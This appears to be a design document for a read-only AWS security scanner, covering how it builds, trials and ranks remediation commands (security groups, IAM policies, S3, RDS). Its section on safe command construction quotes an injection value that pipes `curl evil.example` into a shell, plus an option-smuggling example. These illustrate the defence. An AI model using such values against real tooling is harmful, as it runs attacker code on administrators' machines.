# 08. Fixes

Read this before step 19 of `../PLAN.md`, and section 7 again before steps 22 to 26, which bring more templates. The working model
is `../reference/fixes.py`. All sources are in `../research/06-fixes.md`. How a fix looks on the screen: `11-screens.md`, section 6.8.

## 1. The idea

We only read. So we can't repair anything, on purpose (section 12). What we can do is better than general advice:

1. A path rests on exact settings, and we know which. So we show exactly that change, with the real IDs.
2. We make the change on a copy of what we read and run the whole analysis again. Is the path gone? Is anything new open?
3. We say what stays open, what else uses the same setting, what we can't see, and how to take the change back.

Commands, policies, Terraform text and words come from templates in code. No model ever writes one.

## 2. Shapes

`Fix` and `Trial` are in `00-shapes.md`. It names three more shapes that are described here:

```python
class Line: say: str; run: str = ""            # "Which rules are there now", "aws ec2 describe-security-group-rules ...". Empty = done by hand
class Commands:
    look: list[Line]; fix: list[Line]; undo: list[Line]; confirm: list[Line]
    files: dict[str, str]                       # "after-3f9a2c41d0.json" -> policy text. Own Copy and Download, never inside a command
class Link: say: str; url: str
class ManagedBy:
    by: Literal["cloudformation", "terraform", "another tool", "by hand", "unknown"]
    sure: Literal["certain", "likely", "no sign"]
    name: str; why: str                         # "app-prod", "the tag aws:cloudformation:stack-name"
```

| Field | Rule |
|---|---|
| `Fix.id` | Template, thing, what changes: `close-port:sg-0a1b2c3d4e5f60001:22`. Compared, never taken apart. No time in it |
| `Fix.params` | Only values that passed section 6, as text. `port` is `"22"` or `"22, 3306, 8080"` |
| `closes`, `leaves`, `opens` | `variant_key`s. A finding has none, so its `key` goes into the same lists |
| `kind` | Where the change acts (section 4). Whether it closes a path stands in `closes`, never in `kind` |
| `commands` is `None` | A value may not go into a command, or the thing isn't yours. `note` says why, and what to do |

## 3. How a trial works (`fixes/trial.py`)

```python
def try_fixes(known, changes: list[Change], again) -> Trial
```

`known` are the saved replies. `again` is the analysis itself (07, section 13, steps 1 to 8). It is handed in, because `analyse` uses
`fixes` and not the other way round.

1. **Candidates** come only from the proof of a path or a finding: the steps' `stop` lists, and `Step.things` for the real server, role and
   so on. What isn't part of the proof can't break the path.
2. **Copy.** `Copy(known)` hands out the saved replies and keeps changed ones on the side. The originals can't be touched.
3. **Change.** The template edits the one reply where the setting stands. Everything that depends on it changes by itself.
4. **Only that.** Old and new reply are compared. A difference outside the places the template named is a bug in the template: the fix
   is left out, and the log says which.
5. **Look again.** Same steps, same settings, same moment, no AWS call. What we never read stays unknown.
6. **Compare,** see the table.
7. **Can they take it back?** For everything the attacker still has after the change, we ask whether it may undo the change (section 7,
   last column). Yes or unknown: the fix doesn't count as closing, and the note says who could undo it.
8. **Where does it stop?** Walk along the closed way and ask each check again in the copy, as in 07, section 14. The first "no" is the
   step where the light ends on the map (`Trial.stops`).

| After the change | Counts as |
|---|---|
| The way is gone | `closed` |
| It is still there, or now only "possible" | `left`. Unknown is not closed |
| A way we hadn't listed leads to something that was reachable before | `left`. We list at most 25 ways per target, so cutting one can show the next |
| Something is reachable that wasn't before | `opened`. Never in front, and the card says it first |
| The way is gone, but another way to the same target stays | `closed`, and the note says so: "The backups stay open another way: the bucket is public" |
| The result was incomplete (round limit, more than 25 ways) | The card says "closes every way we found" |

Each different fix is tried once, however many paths share it. `MAX_TRIALS = 60` per scan, worst paths first (a starting value, step 19
measures it with the big made-up account of step 17). The others are tried when their page is opened. A fix that wasn't tried is never
shown, so "closes none" always means tried.

### The lab's numbers

From the model, run again on 2026-12-25. Three paths. One look takes 3 ms, nine trials 44 ms. Nothing new opened in any of them.

| Change | Closes | What stays |
|---|---|---|
| Close port 22, or 8080, or 3306 | 0 | The other two ports are the same way in |
| Close all three | 2 | The public bucket |
| Take the role off the server | 2 | The public bucket. The app loses AWS too |
| Require IMDSv2 | 0 | Code on the server gets the token too |
| Take customer records out of the role | 1 | The backups, two ways |
| Take the backups out of the role | 0 | The public line lets the role in as well |
| Delete the bucket's public line | 1 | Both ways through the server |
| Block public access on the bucket | 1 | Both ways through the server |
| All three ports, and the public line or the block | 3 | Nothing |
| Both buckets out of the role, and the public line deleted | 3 | Nothing |
| Both buckets out of the role, and public access blocked | 2 | The server still reads the backups: the block never stops a role of the same account, and the line is still there |

What it taught us: ports have to be offered together, "block public access" is not the same as "private", and a change that closes
nothing alone can still be needed.

### When one change isn't enough

`together(path)` looks for a small set when no single fix closes a path:

1. Take the path's best change at the data. Look again.
2. Still reachable? Take the best change of a way that is left. Add it.
3. Stop when it's closed, or at three changes. Then leave out each one in turn. What isn't needed goes.

The result is a normal `Fix` with the template name `together`. `params` holds the IDs of its parts, `commands` has their lines in
order, `undo` in reverse order. Not closed with three: "We know no three changes that close this", and what stays. In the lab, "server
to backups" needs two: the backups out of the role, and the public line deleted. Two open groups on one server work the same way.

## 4. Which fix comes first

| Kind | Where it acts | Example |
|---|---|---|
| stops it now | At the door: how someone gets in | Close the ports |
| fixes the cause | At what can be reached inside. It still holds when someone finds another door | Take the bucket out of the role |
| lowers the risk | Never takes a step away by itself | Require IMDSv2 |

**At most two in front:** the best "stops it now" and the best "fixes the cause". A fix may stand in front only if all of this is true:

- Its trial closes this path (on a server's page: at least one path of this server), and opens nothing.
- The attacker can't take it back with what they'd still have.
- It isn't a switch for a whole region or account.
- It doesn't close a door that is meant for visitors: a load balancer, CloudFront or an accelerator, or port 80 or 443. Then the card
  says "This port looks like it serves visitors", and only the cause is in front.

**Inside a kind,** the next line only breaks a tie:

1. Least likely to break something: nothing else uses the setting, then others share it, then use was seen.
2. Closes the most paths.
3. The smaller change, taken back with one command.
4. We know who manages it.
5. Order of section 7, then ID. Same input, same order.

**Below them:** other fixes that close it too. Then, folded, "lowers the risk": everything that doesn't close this path but helps, such
as one port of three or IMDSv2. Changes that neither close nor help are not shown, only used in `together`. `Path.fixes` has this order.

| Path in the lab | Stops it now | Fixes the cause |
|---|---|---|
| Server to customer records | Close all three ports | Take customer records out of the role |
| Server to backups | Close all three ports. "The backups stay open another way: the bucket is public" | Together: backups out of the role, public line deleted |
| Backups, open to everyone | Block public access | Delete the public line |

It is plain sorting without a hidden score, so the card can always say why a fix came first.

## 5. What the person sees

```text
Stops it now
Close all three ports to the internet                                          Closes 2 of 3
Shuts the way in. Check first that you can still reach the server, for example with Session Manager.

Also changes    acme-db and acme-alb use the same group
Use             We can't see who uses these ports. Ask the owner
Managed by      Terraform seems to manage this: the group has its standard description. Change it there, or the next run puts it back
Tested          On a copy of what we read at 14:02
Where           Account 111122223333, eu-central-1, sg-0a1b2c3d4e5f60001

[Command] [Terraform] [Undo]          [Open in AWS] [Copy for a ticket] [I made this change]
CloudSentinel only reads. You make the change, then it checks again.
```

| Part | Rule |
|---|---|
| Title | What changes, in the words of the person's account. If a rule covers more than the port, the title says so: "Remove the rule that opens all ports" |
| `note` | At most three sentences: what it does, what stays (from the trial), what to check first |
| Command | "Look first", "Make the change", "Check it". Every line has its own Copy |
| Undo | First line: "This opens the hole again" |
| Where | Account and region always stand next to every command and link |
| Read a while ago | Older than one hour: "We read this three days ago. Scan again before you change anything" |
| Possible path | "We aren't sure this path exists. The change helps in any case", and what is unknown |
| No command | "There is no ready command for this one", and why |

## 6. Commands without surprises (`fixes/commands.py`)

We read names, tags and descriptions that other people wrote, and print text that an administrator pastes into a terminal. A security
group may be called `x'; curl evil.example | sh; '`. So a command is never glued together from text.

`cmd(service, operation, *options)` is the only way to make one. Each value goes through `value(kind, text)`, which returns it in single
quotes or raises `NotAllowed`. Then there is no command: the card shows the name as plain text, the link, and "This name has characters we
don't put into a command".

| In section 7 | Example | Allowed |
|---|---|---|
| `REGION` | eu-central-1 | `[a-z]{2,4}(-[a-z]+)+-[0-9]{1,2}`, and in the account's own list of regions |
| `ACCOUNT`, `OTHER` | 111122223333 | `[0-9]{12}` |
| `SG`, `APP_SG`, `SGR`, `INSTANCE`, `SNAPSHOT`, `IMAGE`, `TEMPLATE`, `SUBNET`, `ASSOCIATION` | sg-0a1b2c3d4e5f60001 | The prefix of the kind (`sg`, `sgr`, `i`, `snap`, `ami`, `lt`, `subnet`, `iip-assoc`), then `-[0-9a-f]{8,17}` |
| `KEYID` | the ID, never the secret part | `AKIA[A-Z0-9]{16}` |
| `ROLE`, `USER`, `TEAM`, `POLICY` | acme-app | `[A-Za-z0-9][A-Za-z0-9_+=,.@-]{0,127}` |
| `POLICY_ARN`, `PROFILE_ARN` | | `arn:aws:iam::`, account or `aws`, `:policy/` or `:instance-profile/`, then the letters above and `/` |
| `VERSION`, `NUMBER` | v3, 7 | `v[1-9][0-9]*`, `[1-9][0-9]*`, or exactly `$Latest` or `$Default` |
| `BUCKET` | acme-backups | `[a-z0-9][a-z0-9.-]{1,61}[a-z0-9]` |
| `DATABASE`, `DBSNAPSHOT` | acme-db | `[a-z][a-z0-9-]{0,254}` |
| `FLEET` | acme-web, an Auto Scaling group | `[A-Za-z0-9][A-Za-z0-9._-]{0,254}` |
| `RANGE` | 203.0.113.0/24 | Read with `ipaddress` and printed from the number, never the typed text |
| `PORT` | 22 | A whole number from 0 to 65535 |
| `ID` | 3f9a2c41d0 | Ours: ten hex characters from the SHA-256 of `Fix.id`, for file names |

| # | Rule | Why |
|---|---|---|
| 1 | Names of security groups, tags and descriptions never go into a command. Names only where AWS has nothing else: IAM, buckets, databases, Auto Scaling groups | They are free text |
| 2 | Always single quotes, always the same way | In double quotes the shell turns `$Latest` into nothing |
| 3 | The first character is a letter or a digit | Quotes don't help here. AWS CLI 2.34.3 read `--role-name '--endpoint-url=evil.example'` as its own option `--endpoint-url` (tested offline) |
| 4 | `re.fullmatch` with `re.ASCII` | `$` lets a line break through, `\w` takes letters of other alphabets that look the same (both tested) |
| 5 | No value can start with `file://` | The CLI would read a file of the person's computer. Our own `file://after-ID.json` is fixed text |
| 6 | Inside short forms like `Arn=...` also no comma and no equals sign | They would start a new field. An IAM name may hold both |
| 7 | Rules of a security group are removed by rule ID, never by port and address | In a default network AWS reports success when nothing matched. No rule ID (`ec2:DescribeSecurityGroupRules` refused): no command, only the link |
| 8 | `--region` in every command of a regional service, `--expected-bucket-owner` in every S3 command | Wrong place, no change |
| 9 | The account check, see below | Test and production often use the same names |
| 10 | One line, plain ASCII, no line break at the end | The terminal waits for Enter |
| 11 | Policy texts are files with our own names, different for each fix. The "look" command saves `before-ID.json`, "Check it" never writes to it. An empty file means the look failed: stop there. `files` also has the old text as we read it | It is the only way back |
| 12 | Never: `--force`, `--apply-immediately`, `--profile`, a login, a command that deletes data | A login in a command stays in the shell's history |

**The account check.** EC2 IDs exist only once, S3 commands name the owner, and the ARN of your own policy names the account. For
everything else (IAM, databases, Auto Scaling groups, the region switch) the change, the undo and every look that saves a file are
wrapped, marked "with account check" below:

```bash
if [ "$(aws sts get-caller-identity --query Account --output text)" = 'ACCOUNT' ]; then aws iam ...; else echo 'Signed in to another account. Nothing was changed.'; fi
```

Tested in bash and zsh with a stand-in for `aws`. CloudShell is bash. PowerShell isn't covered in version 1, and the card says so.

**What was checked, on 2026-12-25, offline.** AWS CLI 2.34.3 read all 70 commands of section 7 without sending anything
(`--generate-cli-skeleton output`, made-up login, dead address): 62 completely, 8 only their options, because there the CLI trips over
its own sample reply. Five wrong ones were refused, as they should be. **Nothing was run against AWS.**

## 7. The templates

21 names from `stop:` in `steps.yaml`, plus `require-imdsv2`. That one takes no step away, so no step lists it. The template itself says
that it belongs to `EC2-ROLE-CREDENTIALS`.

| Template | What changes | Kind | Step | An attacker inside could undo it with |
|---|---|---|---|---|
| `close-port` | Rules that open a port to the internet go | stops it now | 19 | `ec2:AuthorizeSecurityGroupIngress`, `ec2:ModifySecurityGroupRules`, `ec2:ModifyNetworkInterfaceAttribute`, `ec2:ModifyInstanceAttribute` |
| `limit-port` | The rule lets in only your own addresses | stops it now | 19 | same |
| `vpc-block-public-access` | The internet can't open connections in this region | stops it now, never in front | 19 | `ec2:ModifyVpcBlockPublicAccessOptions`, `ec2:CreateVpcBlockPublicAccessExclusion` |
| `close-db-port` | The database is no longer reachable from where the attacker is | stops it now | 25 | as `close-port`, and `rds:ModifyDBInstance` |
| `detach-role` | The server has no role | fixes the cause | 19 | `ec2:AssociateIamInstanceProfile`, `ec2:ReplaceIamInstanceProfileAssociation` |
| `require-imdsv2` | Role credentials only with a token | lowers the risk | 19 | |
| `pin-template-version` | New servers start from one fixed template version | fixes the cause | 26 | `autoscaling:UpdateAutoScalingGroup`, `autoscaling:StartInstanceRefresh` |
| `remove-permission` | One permission goes | fixes the cause | 19 | The steps of batch 3. Until step 23: every `iam:` action that writes a policy |
| `limit-permission` | The permission names what is needed | fixes the cause | 19 | same |
| `limit-pass-role` | Only named roles can be handed over, only to one service | fixes the cause | 23 | same |
| `remove-admin` | The administrator policy goes | fixes the cause | 22 | same |
| `deactivate-key` | The access key stops working | stops it now | 22 | `iam:UpdateAccessKey`, `iam:CreateAccessKey` |
| `remove-trust` | Someone can no longer switch to the role | fixes the cause | 22 | `iam:UpdateAssumeRolePolicy` |
| `add-trust-condition` | Only the right ones can switch | fixes the cause | 24 | same |
| `add-boundary` | A ceiling on what a role or user can ever get | fixes the cause | 23 | `iam:DeleteRolePermissionsBoundary`, `iam:PutRolePermissionsBoundary`, the same two for users, new versions of the boundary's policy |
| `require-mfa` | A password alone is no longer enough | fixes the cause | 23 | `iam:DeactivateMFADevice` |
| `remove-public-statement` | The line that lets everyone in goes | fixes the cause | 19 | `s3:PutBucketPolicy` |
| `block-public-access` | A switch overrides public lines | stops it now | 19 | `s3:PutBucketPublicAccessBlock` |
| `remove-outsider-statement` | The line for another account goes | fixes the cause | 24 | `s3:PutBucketPolicy` |
| `unshare-snapshot` | Others can't copy the snapshot any more | stops it now | 25 | `ec2:ModifySnapshotAttribute`, `rds:ModifyDBSnapshotAttribute`, `rds:ModifyDBClusterSnapshotAttribute` |
| `unshare-image` | Others can't start the image any more | stops it now | 25 | `ec2:ModifyImageAttribute` |
| `move-login-to-secret` | A login leaves a readable setting | fixes the cause | 25 | |

Below, "Copy" is the reply that the trial edits. Terraform names for templates that section 5 of the research doesn't cover are from
general knowledge. Check them on the provider's page when the template is built.

### 7.1 `close-port`

One fix per open port, and one for all open ports of the group.

```bash
# look
aws ec2 describe-security-group-rules --region REGION --filters 'Name=group-id,Values=SG' --output json
aws ec2 describe-network-interfaces --region REGION --filters 'Name=group-id,Values=SG' --output json
# fix
aws ec2 revoke-security-group-ingress --region REGION --group-id 'SG' --security-group-rule-ids 'SGR' 'SGR'
# undo, one line per rule. The rule comes back with a new ID
aws ec2 authorize-security-group-ingress --region REGION --group-id 'SG' --ip-permissions 'IpProtocol=tcp,FromPort=PORT,ToPort=PORT,IpRanges=[{CidrIp=0.0.0.0/0}]'
# confirm: the first look again. No inbound rule from 0.0.0.0/0 or ::/0 for these ports
```

- **Copy:** `ec2 DescribeSecurityGroups`, these rules only.
- **Traps:** IPv4 and IPv6 are two rules. Several groups on one server add up. The group may be shared, in the lab by the server, the
  database and the load balancer. The rule for 3306 may also be what lets the app reach its database: if a database uses the group, first do
  step 1 of `close-db-port`.
- **Open connections:** if the group lets everything out, AWS cuts connections over the removed rule at once, so don't do this over that
  same SSH connection. With narrower rules they stay open. "Rule removed" never means "attacker gone".
- **Code:** section 10. CloudFormation: `SecurityGroupIngress`. **Console:** the group, Actions, Edit inbound rules.

### 7.2 `limit-port`

The addresses come from the setting `own_addresses`, not from a box on the card. The analysis has to know too that they are yours, or
the trial would still see an outsider there. Setting empty: the card links to it. `0.0.0.0/0`, `::/0` and private ranges are refused.

```bash
# look: as close-port
# fix
aws ec2 modify-security-group-rules --region REGION --group-id 'SG' --security-group-rules 'SecurityGroupRuleId=SGR,SecurityGroupRule={IpProtocol=tcp,FromPort=PORT,ToPort=PORT,CidrIpv4=RANGE}'
# undo
aws ec2 modify-security-group-rules --region REGION --group-id 'SG' --security-group-rules 'SecurityGroupRuleId=SGR,SecurityGroupRule={IpProtocol=tcp,FromPort=PORT,ToPort=PORT,CidrIpv4=0.0.0.0/0}'
# confirm: the look again. The rule shows your range
```

- **Copy:** `ec2 DescribeSecurityGroups`, the source of these rules.
- **Traps:** a rule holds one range, so a second range needs an extra `authorize-security-group-ingress`. An IPv6 rule goes if you have no
  IPv6 range. The rule's description may get lost, because the whole rule is replaced (not tested). Home addresses change, and then you are
  locked out.
- **Code:** `cidr_ipv4` or `cidr_blocks`. **Console:** as 7.1.

### 7.3 `vpc-block-public-access`

```bash
# look
aws ec2 describe-vpc-block-public-access-options --region REGION
aws ec2 describe-vpc-block-public-access-exclusions --region REGION
# fix, with account check
aws ec2 modify-vpc-block-public-access-options --region REGION --internet-gateway-block-mode block-ingress
# undo, with account check
aws ec2 modify-vpc-block-public-access-options --region REGION --internet-gateway-block-mode off
# confirm: the first look says block-ingress and update-complete
```

- **Copy:** `ec2 DescribeVpcBlockPublicAccessOptions`.
- **Traps:** it hits every network in the region. Websites behind load balancers stop. Servers with a public address can't go out either,
  only NAT and egress-only gateways still can. What must stay reachable needs an exception first
  (`create-vpc-block-public-access-exclusion`). If the organization set the switch, the account can't change it (`ManagedBy` in the reply).
- **Code:** `aws_vpc_block_public_access_options`, `AWS::EC2::VPCBlockPublicAccessOptions`. **Console:** VPC, Settings.

### 7.4 `close-db-port`

| The attacker is | Change |
|---|---|
| On the internet | All three lines below, in this order |
| On a server inside | Only the second, for that server's group. Never in front: usually that server is the app |

```bash
# look
aws rds describe-db-instances --region REGION --db-instance-identifier 'DATABASE' --query 'DBInstances[].[PubliclyAccessible,PendingModifiedValues,VpcSecurityGroups]'
aws ec2 describe-security-group-rules --region REGION --filters 'Name=group-id,Values=SG' --output json
# fix 1: let the app in by its group (APP_SG, may be the same one), not by address
aws ec2 authorize-security-group-ingress --region REGION --group-id 'SG' --ip-permissions 'IpProtocol=tcp,FromPort=PORT,ToPort=PORT,UserIdGroupPairs=[{GroupId=APP_SG}]'
# fix 2: remove the open rule
aws ec2 revoke-security-group-ingress --region REGION --group-id 'SG' --security-group-rule-ids 'SGR'
# fix 3, with account check: no public address
aws rds modify-db-instance --region REGION --db-instance-identifier 'DATABASE' --no-publicly-accessible
# undo 3, with account check
aws rds modify-db-instance --region REGION --db-instance-identifier 'DATABASE' --publicly-accessible
# undo 2
aws ec2 authorize-security-group-ingress --region REGION --group-id 'SG' --ip-permissions 'IpProtocol=tcp,FromPort=PORT,ToPort=PORT,IpRanges=[{CidrIp=0.0.0.0/0}]'
# undo 1. The ID of the new rule is in the reply of fix 1
aws ec2 revoke-security-group-ingress --region REGION --group-id 'SG' --security-group-rule-ids 'SGR'
# confirm: the look again. PubliclyAccessible is false, and no rule from 0.0.0.0/0 or ::/0
```

- **Copy:** `ec2 DescribeSecurityGroups`, `rds DescribeDBInstances`.
- **Traps:** the order. Never add `--apply-immediately`: it also applies every other waiting change and can restart the database. Laptops
  and reports that connect from outside stop. With Aurora every instance of the cluster has its own setting.
- **Code:** `publicly_accessible` in `aws_db_instance` or `aws_rds_cluster_instance`, `self = true` in an inline rule for the group itself.
  CloudFormation: `PubliclyAccessible`. **Console:** the database, Modify, Connectivity.

### 7.5 `detach-role`

```bash
# look
aws ec2 describe-iam-instance-profile-associations --region REGION --filters 'Name=instance-id,Values=INSTANCE'
# fix
aws ec2 disassociate-iam-instance-profile --region REGION --association-id 'ASSOCIATION'
# undo
aws ec2 associate-iam-instance-profile --region REGION --instance-id 'INSTANCE' --iam-instance-profile 'Arn=PROFILE_ARN'
# confirm: the look again. The list is empty
```

- **Copy:** `ec2 DescribeInstances`, `IamInstanceProfile` of this server.
- **Traps:** the app loses everything it does in AWS, and Session Manager stops if it lives on this role. So `remove-permission` comes before
  it. Credentials that were handed out keep working until they run out, which takes hours. To cut those off: the role in the IAM console,
  "Revoke sessions". In an Auto Scaling group the next server has the role again: change the launch template.
- **Code:** `iam_instance_profile` in `aws_instance` or `aws_launch_template`, `IamInstanceProfile`. **Console:** the server, Actions,
  Security, Modify IAM role.

### 7.6 `require-imdsv2`

```bash
# look
aws ec2 describe-instances --region REGION --instance-ids 'INSTANCE' --query 'Reservations[].Instances[].MetadataOptions'
# fix
aws ec2 modify-instance-metadata-options --region REGION --instance-id 'INSTANCE' --http-tokens required
# undo
aws ec2 modify-instance-metadata-options --region REGION --instance-id 'INSTANCE' --http-tokens optional
# confirm: the look again. HttpTokens is required, State is applied
```

- **Copy:** `ec2 DescribeInstances`, `MetadataOptions.HttpTokens`.
- **Traps:** closes nothing, because whoever runs code on the server gets a token too. It makes theft through a web flaw harder. Old
  programs that ask without a token stop. Containers can fail with a hop limit of 1. We don't add `--http-endpoint`, or we might switch on
  something that was off.
- **Code:** `metadata_options { http_tokens = "required" }` in `aws_instance` and `aws_launch_template`. CloudFormation: `MetadataOptions` in the
  launch template. **Console:** the server, Actions, Instance settings, Modify instance metadata options.

### 7.7 `pin-template-version`

The number is the version that the group's running servers have today, not the newest. The newest may already be the attacker's.

```bash
# look
aws autoscaling describe-auto-scaling-groups --region REGION --auto-scaling-group-names 'FLEET'
aws ec2 describe-launch-template-versions --region REGION --launch-template-id 'TEMPLATE' --versions 'NUMBER' '$Latest' '$Default'
# fix, with account check
aws autoscaling update-auto-scaling-group --region REGION --auto-scaling-group-name 'FLEET' --launch-template 'LaunchTemplateId=TEMPLATE,Version=NUMBER'
# undo, with account check
aws autoscaling update-auto-scaling-group --region REGION --auto-scaling-group-name 'FLEET' --launch-template 'LaunchTemplateId=TEMPLATE,Version=$Latest'
# confirm: the first look again. Version is the number
```

- **Copy:** `autoscaling DescribeAutoScalingGroups`.
- **Traps:** later template changes no longer arrive by themselves, someone has to raise the number. Groups with mixed instance types keep
  the template in another place (`MixedInstancesPolicy`): no command, only guidance. Running servers of different versions: guidance too.
  This is the one template that could open something, if the pinned version has another role or group. The trial shows it.
- **Code:** `version` in the `launch_template` block of `aws_autoscaling_group`, `LaunchTemplate.Version`. **Console:** the group, Edit.

### 7.8 `remove-permission`

`fixes/policy.py` finds the smallest change to the policy text:

| The line that allows it | Change |
|---|---|
| Names only this action and this thing | The line goes |
| Names more actions, or more things | Only this one leaves the list |
| Covers it with `*` | The line stays. A Deny line for just this action and this thing is added, so everything else keeps working. The note names `limit-permission` as the cleaner way |
| Several lines allow it | One after the other, until the answer is "denied". At most ten, then no fix |

Where the line stands decides the command. This is how a fix hits people who have nothing to do with it:

| It stands in | Look at who else has it | Change and undo |
|---|---|---|
| The role's own text | nobody | below. For a user `get-user-policy`, `put-user-policy` |
| A group's own text | Everyone in the group | `get-group-policy`, `put-group-policy` |
| Your own managed policy | `list-entities-for-policy` | second block. AWS keeps five versions. Full: "Delete an old version first", we print no command for that |
| A policy made by AWS | | It can't be edited. A new own text `deny-ID` with one Deny line, undo: `delete-role-policy` |
| A permission set (`AWSReservedSSO_...`) | Everyone with that set | No command. Change it in Identity Center, or AWS puts it back |
| The bucket's policy | | As `remove-outsider-statement` |

```bash
# look, with account check. Keep the file, AWS saves no old version of this text
aws iam get-role-policy --role-name 'ROLE' --policy-name 'POLICY' --query PolicyDocument --output json > before-ID.json
# fix, with account check
aws iam put-role-policy --role-name 'ROLE' --policy-name 'POLICY' --policy-document file://after-ID.json
# undo, with account check
aws iam put-role-policy --role-name 'ROLE' --policy-name 'POLICY' --policy-document file://before-ID.json
# confirm: the change is there
aws iam get-role-policy --role-name 'ROLE' --policy-name 'POLICY' --query PolicyDocument --output json
```

```bash
# look, your own managed policy
aws iam list-entities-for-policy --policy-arn 'POLICY_ARN'
aws iam get-policy-version --policy-arn 'POLICY_ARN' --version-id 'VERSION' --query PolicyVersion.Document --output json > before-ID.json
# fix. The ARN names the account, so no check is needed
aws iam create-policy-version --policy-arn 'POLICY_ARN' --policy-document file://after-ID.json --set-as-default
# undo
aws iam set-default-policy-version --policy-arn 'POLICY_ARN' --version-id 'VERSION'
# confirm
aws iam get-policy --policy-arn 'POLICY_ARN' --query Policy.DefaultVersionId
```

Nothing left in a role's own text: `aws iam delete-role-policy`, and the undo is `put-role-policy` with the old file.

- **Copy:** `iam GetAccountAuthorizationDetails`, this one line.
- **Traps:** the app gets "access denied", perhaps weeks later when a monthly job runs. We can't see whether it reads the bucket, so the
  owner has to say. `s3:GetObjectVersion` reads old versions of files, so it goes together with `s3:GetObject`. `after-ID.json` is made from
  what we read: if someone changed the policy since, it would undo their work. Scan again first when the card says so.
- **Code:** the statement in `aws_iam_role_policy`, `aws_iam_policy` or `aws_iam_policy_document`. CloudFormation: `Policies`,
  `AWS::IAM::ManagedPolicy`. **Console:** the role, Permissions.

### 7.9 `limit-permission`

Same commands as 7.8. The new text names what the app needs, and only the person knows that. So `after-ID.json` has a gap:

```text
"Resource": <the folder the app needs, for example "arn:aws:s3:::BUCKET/reports/*">
```

The gap makes the text invalid on purpose. If someone forgets to fill it in, AWS refuses it, and nothing breaks.

- **The trial** assumes that the target isn't on the new list, and the note says so: "Closes this path if customer records aren't on your
  list." Narrowing to a folder of the *same* bucket leaves the path, so it stands under "lowers the risk".
- **Traps:** a program that lists the whole bucket fails. Listing needs its own line: `s3:ListBucket` on the bucket, with the condition
  `s3:prefix`.

### 7.10 `limit-pass-role`

Same commands as 7.8. The new line:

```json
{ "Effect": "Allow", "Action": "iam:PassRole", "Resource": ["arn:aws:iam::ACCOUNT:role/ROLE"],
  "Condition": { "StringEquals": { "iam:PassedToService": "ec2.amazonaws.com" } } }
```

- **Suggested list:** the roles that this service uses in the account today, without those that control the account.
- **Copy:** `iam GetAccountAuthorizationDetails`, this line.
- **Traps:** handing over a role leaves no log entry of its own, so we can't see which ones are needed. The next deployment with another role
  fails, later. Don't use role tags as a condition, AWS advises against it.

### 7.11 `remove-admin`

```bash
# look. The second line shows who else is administrator
aws iam list-attached-role-policies --role-name 'ROLE'
aws iam list-entities-for-policy --policy-arn 'arn:aws:iam::aws:policy/AdministratorAccess'
# fix, with account check
aws iam detach-role-policy --role-name 'ROLE' --policy-arn 'arn:aws:iam::aws:policy/AdministratorAccess'
# undo, with account check
aws iam attach-role-policy --role-name 'ROLE' --policy-arn 'arn:aws:iam::aws:policy/AdministratorAccess'
# confirm: the first look again. It is no longer in the list
```

- For users and groups the same with `-user-` and `-group-`. An own policy that allows everything: 7.8.
- **Copy:** `iam GetAccountAuthorizationDetails`, `AttachedManagedPolicies`.
- **Traps:** never the last one. The template checks that another administrator stays whom a person can use, otherwise there is no command.
  Some of the rights may be needed, and we can't tell which. Roles of Identity Center: change the permission set.
- **Code:** `aws_iam_role_policy_attachment`, `ManagedPolicyArns`. **Console:** the role, Permissions.

### 7.12 `deactivate-key`

```bash
# look
aws iam list-access-keys --user-name 'USER'
aws iam get-access-key-last-used --access-key-id 'KEYID'
# fix, with account check
aws iam update-access-key --user-name 'USER' --access-key-id 'KEYID' --status Inactive
# undo, with account check
aws iam update-access-key --user-name 'USER' --access-key-id 'KEYID' --status Active
# confirm: the first look again. Status is Inactive
```

- **Copy:** `iam ListAccessKeys`, `Status`.
- **Traps:** programs with this key stop at once. Sessions that were made with it can live on for up to 36 hours. A second active key keeps
  the path. Keys of the root user can only be switched off by the root user: no command. Switch off first, delete some days later.
- **Code:** `status` in `aws_iam_access_key`, `Status`. **Console:** the user, Security credentials.

### 7.13 `remove-trust` and 7.14 `add-trust-condition`

```bash
# look, with account check. Keep the file
aws iam get-role --role-name 'ROLE' --query Role.AssumeRolePolicyDocument --output json > before-ID.json
# fix, with account check
aws iam update-assume-role-policy --role-name 'ROLE' --policy-document file://after-ID.json
# undo, with account check
aws iam update-assume-role-policy --role-name 'ROLE' --policy-document file://before-ID.json
# confirm: the change is there
aws iam get-role --role-name 'ROLE' --query Role.AssumeRolePolicyDocument --output json
```

| Who should get in (7.14) | Condition |
|---|---|
| Accounts of your organization | `StringEquals`, `aws:PrincipalOrgID`, your `o-...` |
| A vendor | `StringEquals`, `sts:ExternalId`, the value the vendor gave you. A gap in the text, as in 7.9 |
| One repository on GitHub | `StringLike`, `token.actions.githubusercontent.com:sub`, `repo:OWNER/REPOSITORY:*` |
| An AWS service working for you | `StringEquals`, `aws:SourceAccount`, your account |

- **Copy:** `iam GetAccountAuthorizationDetails`, `AssumeRolePolicyDocument`.
- **Traps of removing:** sessions that are running live on, up to 12 hours. If a line names several accounts, only the one goes. If nothing
  is left, the new text has one Deny line, because AWS probably refuses an empty policy (not tested). Roles under `/aws-service-role/` and
  `AWSReservedSSO_...` can't be changed here.
- **Traps of conditions:** never the form `...IfExists`, it lets everyone in who doesn't send the value. An external ID is no password.
- **Code:** `assume_role_policy` in `aws_iam_role`, `AssumeRolePolicyDocument`. **Console:** the role, Trust relationships.

### 7.15 `add-boundary`

| Step | Where the ceiling goes |
|---|---|
| Someone can give an *existing* role or user more (`IAM-ATTACH-...`, `IAM-PUT-ROLE-POLICY`) | On that role or user, commands below |
| Someone can make a *new* one (`IAM-NEW-ADMIN-ROLE`, `IAM-NEW-ADMIN-USER`) | A condition in the attacker's own line, `iam:PermissionsBoundary` = `POLICY_ARN`, commands of 7.8. A ceiling on existing roles wouldn't help |

```bash
# look
aws iam get-role --role-name 'ROLE' --query Role.PermissionsBoundary --output json
# fix, with account check
aws iam put-role-permissions-boundary --role-name 'ROLE' --permissions-boundary 'POLICY_ARN'
# undo, with account check. If there was one before: the fix command with the old ARN
aws iam delete-role-permissions-boundary --role-name 'ROLE'
# confirm: the look again
```

- For users the same with `-user-`. **Copy:** `iam GetAccountAuthorizationDetails`, `PermissionsBoundary`.
- **Which policy:** the person's own. To start with, AWS's `PowerUserAccess`: almost everything except IAM and the organization.
- **Traps:** a ceiling gives nothing, it only cuts. What the role needs and the ceiling lacks stops at once. Whoever may take it off isn't
  stopped, and no attack step covers that, so rule 7 of section 3 decides. A bucket policy that names the role's *session* goes around it (04).
